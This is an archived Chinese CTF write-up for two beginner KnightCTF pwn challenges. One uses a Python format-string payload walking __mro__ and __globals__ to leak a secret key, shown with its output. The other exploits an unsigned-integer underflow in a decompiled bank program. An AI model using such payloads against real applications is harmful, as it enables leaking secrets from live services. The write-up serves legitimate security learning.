---
title: KnightCTF
author: nyyyddddn
blog_name: nyyyddddn
blog_url: https://nyyyddddn.github.io/
source_url: https://nyyyddddn.github.io/2025/01/27/KnightCTF
published_at: '2025-01-27'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: pwn嘛，因为学校那边的事情，好久没有打ctf了，找个beginner难度的ctf热身一下 Knight’s Secretpyjail?? 题目自定义了一个person类，可以访问person类的属性，方法。题目目标只需要获取程序环境中的key，通过内置方法
  mro返回的继承链数组来获取object
license: 版权归原作者所有
content_hash: sha256:4aa9d3516b0da5a9d718c5f9a2b584480019c7a035e3b3899e5d2195b325df1d
---

> **原文标题**：KnightCTF
> **作者 / 博客**：nyyyddddn（[nyyyddddn](https://nyyyddddn.github.io/)）
> **原文链接**：<https://nyyyddddn.github.io/2025/01/27/KnightCTF>
> **发布日期**：2025-01-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# pwn

嘛，因为学校那边的事情，好久没有打ctf了，找个beginner难度的ctf热身一下

## Knight’s Secret

pyjail?? 题目自定义了一个person类，可以访问person类的属性，方法。题目目标只需要获取程序环境中的key，通过内置方法 mro返回的继承链数组来获取object对象，拿到object对象后就可以通过globals内置方法去检索程序中有的属性 方法拿到key

exp

```bash
Enter your secret: {person_obj.__class__.__mro__[0].__init__.__globals__}
Output: {'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <_frozen_importlib_external.SourceFileLoader object at 0x76a7e6a7b920>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, '__file__': '/challenge/challenge.py', '__cached__': None, 'CONFIG': {'KEY': '_KNIGHTSECRET2025_'}, 'Person': <class '__main__.Person'>, 'fun': <function fun at 0x76a7e6a62340>, 'main': <function main at 0x76a7e6840d60>}
```

## Knight Bank

整数溢出，让uint溢出就好了

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  unsigned int v4; // [rsp+8h] [rbp-8h] BYREF
  unsigned int v5; // [rsp+Ch] [rbp-4h]

  v5 = 1000;
  puts("Welcome to the Knight Bank!");
  fflush(_bss_start);
  printf("Your current balance is: %u\n", 1000LL);
  fflush(_bss_start);
  printf("Enter the amount you want to withdraw: ");
  fflush(_bss_start);
  if ( (unsigned int)__isoc99_scanf("%u", &v4) == 1 )
  {
    if ( v4 <= 0xF4240 )
    {
      v5 -= v4;
      printf("You withdrew %u. Your new balance is %u.\n", v4, v5);
      fflush(_bss_start);
      if ( v5 <= 0xF4240 )
      {
        puts("Better luck next time!");
        fflush(_bss_start);
      }
      else
      {
        win_prize();
      }
      return 0;
    }
    else
    {
      puts("Error: You cannot withdraw more than 1,000,000 at a time.");
      fflush(_bss_start);
      return 1;
    }
  }
  else
  {
    puts("Invalid input. Exiting.");
    fflush(_bss_start);
    return 1;
  }
}

int win_prize()
{
  puts("Congratulations! You win the prize!");
  fflush(_bss_start);
  return system("cat flag.txt");
}
```

exp

```
1001
```

Ciallo～(∠・ω< )⌒★
